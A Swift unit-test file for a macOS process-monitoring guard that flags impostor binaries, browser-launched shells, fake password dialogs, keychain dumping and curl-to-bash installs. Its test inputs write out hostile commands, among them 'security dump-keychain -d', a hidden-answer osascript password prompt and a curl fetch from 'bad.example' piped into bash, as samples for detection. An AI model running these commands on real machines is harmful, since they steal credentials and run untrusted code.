import XCTest
@testable import LurchCore

final class GuardTests: XCTestCase {
    let home = "/Users/x"
    let chromePath = "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"

    func program(_ path: String, _ maker: Maker, _ args: [String] = [], pid: Int32 = 10, group: Int32 = 10) -> Program {
        Program(id: ProcID(pid: pid, start: "s"), ppid: 1, group: group, path: path,
                arguments: args.isEmpty ? [] : [path] + args, maker: maker)
    }
    func kinds(_ p: Program, parent: Program? = nil, group: [Program] = [], helpers: Set<String> = []) -> [Finding.Kind] {
        Rules.check(p, parent: parent, group: group, helpers: helpers, home: home).map(\.kind)
    }

    func testOrdinaryProgramsAreLeftAlone() {
        XCTAssertEqual(kinds(program("/System/Library/CoreServices/Finder.app/Contents/MacOS/Finder", .apple)), [])
        XCTAssertEqual(kinds(program("/Applications/Zoom.app/Contents/MacOS/zoom", .developer)), [])
        XCTAssertEqual(kinds(program("/opt/homebrew/bin/zsh", .unverified)), [])
        XCTAssertEqual(kinds(program("/Users/x/Downloads/Installer.app/Contents/MacOS/Installer", .developer)), [])
        XCTAssertEqual(kinds(program("/private/var/db/x/com.apple.thing", .unknown)), [])
        let terminal = program("/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", .apple, pid: 2)
        XCTAssertEqual(kinds(program("/bin/zsh", .apple, ["-l"]), parent: terminal), [])
        XCTAssertEqual(kinds(program("/usr/bin/osascript", .apple, ["-e", "display dialog \"Hi\""]), parent: terminal), [])
    }

    func testUnknownProgramInAThrowawayFolder() {
        XCTAssertEqual(kinds(program("/private/tmp/update", .unverified)), [.oddPlace])
        XCTAssertEqual(kinds(program("/Users/x/Downloads/crack", .unverified)), [.oddPlace])
        XCTAssertEqual(kinds(program("/Users/x/Downloads2/tool", .unverified)), [])
    }

    func testImpostorsAndTampering() {
        XCTAssertEqual(kinds(program("/Users/x/Library/WindowServer", .unverified)), [.impostor])
        XCTAssertEqual(kinds(program("/Applications/A.app/Contents/MacOS/softwareupdated", .developer)), [.impostor])
        XCTAssertEqual(kinds(program("/usr/libexec/securityd", .apple)), [])
        XCTAssertEqual(kinds(program("/Applications/A.app/Contents/MacOS/A", .tampered)), [.tampered])
    }

    func testChromeStartingPrograms() {
        let chrome = program(chromePath, .developer, pid: 2)
        XCTAssertEqual(kinds(program("/bin/sh", .apple, ["-c", "id"]), parent: chrome), [.browserLaunch])
        XCTAssertEqual(kinds(program("/usr/bin/osascript", .apple), parent: chrome), [.browserLaunch])
        // Its own helpers, and programs that extensions registered, belong there.
        XCTAssertEqual(kinds(program("/Applications/Google Chrome.app/Contents/Frameworks/x/Google Chrome Helper", .developer), parent: chrome), [])
        XCTAssertEqual(kinds(program("/bin/sh", .apple, ["/Users/x/host.sh"]), parent: chrome, helpers: ["/Users/x/host.sh"]), [])
        XCTAssertEqual(kinds(program("/Applications/R.app/Contents/MacOS/R", .developer), parent: chrome), [])
        let mail = program("/System/Applications/Mail.app/Contents/MacOS/Mail", .apple, pid: 2)
        XCTAssertEqual(kinds(program("/bin/bash", .apple), parent: mail), [.browserLaunch])
    }

    func testPasswordTraps() {
        XCTAssertEqual(kinds(program("/usr/bin/osascript", .apple, ["-e", "display dialog \"Password\" default answer \"\" with hidden answer"])), [.passwordTrap])
        XCTAssertEqual(kinds(program("/usr/bin/security", .apple, ["dump-keychain", "-d"])), [.passwordTheft])
        XCTAssertEqual(kinds(program("/usr/bin/security", .apple, ["find-identity"])), [])
        XCTAssertEqual(kinds(program("/usr/bin/dscl", .apple, [".", "-authonly", "x"])), [.passwordTheft])
    }

    func testPastedCommands() {
        let curl = program("/usr/bin/curl", .apple, ["-fsSL", "https://bad.example/x?a=1"], pid: 11)
        let f = Rules.check(program("/bin/bash", .apple), parent: nil, group: [curl], helpers: [], home: home)
        XCTAssertEqual(f.map(\.kind), [.downloadAndRun])
        XCTAssertTrue(f[0].body.contains("bad.example"))
        XCTAssertFalse(f[0].body.contains("a=1"))       // the address may hold something private
        XCTAssertEqual(kinds(program("/bin/bash", .apple, ["-s"]), group: [curl]), [.downloadAndRun])
        XCTAssertEqual(kinds(program("/bin/bash", .apple, ["build.sh"]), group: [curl]), [])
        XCTAssertEqual(kinds(program("/usr/bin/jq", .apple), group: [curl]), [])
    }

    func testPipedShellWhenTheDownloadIsAlreadyOver() {
        let zsh = program("/bin/zsh", .apple, ["-l"], pid: 2)
        var bash = program("/bin/bash", .apple)
        XCTAssertEqual(kinds(bash, parent: zsh), [])
        bash.isPiped = true
        XCTAssertEqual(kinds(bash, parent: zsh), [.downloadAndRun])
        XCTAssertEqual(kinds(bash, parent: program("/Applications/IDE.app/Contents/MacOS/IDE", .developer, pid: 2)), [])
        var script = program("/bin/bash", .apple, ["build.sh"])
        script.isPiped = true
        XCTAssertEqual(kinds(script, parent: zsh), [])
    }

    func testAllowingIsNarrow() {
        func key(_ path: String) -> String { Rules.check(program(path, .unverified), parent: nil, group: [], helpers: [], home: home)[0].key }
        XCTAssertEqual(key("/tmp/a"), key("/tmp/a"))
        XCTAssertNotEqual(key("/tmp/a"), key("/tmp/b"))
    }

    func testStartupItems() {
        let a = StartupItem(file: "/L/a.plist", plist: ["ProgramArguments": ["/bin/a", "-x"]])!
        let b = StartupItem(file: "/L/b.plist", plist: ["Program": "/bin/b"])!
        XCTAssertNil(StartupItem(file: "/L/c.plist", plist: ["Label": "c"]))
        XCTAssertEqual(StartupItem.changes(from: ["/L/a.plist": a], to: ["/L/a.plist": a, "/L/b.plist": b]), [b])
        var changed = a; changed.arguments = ["/bin/a", "-y"]
        XCTAssertEqual(StartupItem.changes(from: ["/L/a.plist": a], to: ["/L/a.plist": changed]), [changed])
        XCTAssertEqual(StartupItem.changes(from: ["/L/a.plist": a], to: [:]), [])
        XCTAssertTrue(a.finding(maker: .unverified, changed: false, home: home).advice.contains("Malware"))
        XCTAssertFalse(a.finding(maker: .developer, changed: false, home: home).advice.contains("Malware"))
        XCTAssertNotEqual(a.finding(maker: .apple, changed: false, home: home).key, changed.finding(maker: .apple, changed: true, home: home).key)
    }
}
